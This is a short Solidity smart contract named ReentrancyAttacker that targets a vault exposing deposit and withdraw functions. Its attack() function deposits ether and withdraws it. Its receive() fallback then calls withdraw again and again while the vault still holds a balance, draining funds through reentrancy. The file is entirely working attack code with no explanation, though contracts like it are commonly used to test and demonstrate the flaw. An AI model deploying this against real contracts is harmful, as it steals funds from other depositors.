// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public immutable vault;

    constructor(IVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) {
            vault.withdraw();
        }
    }
}
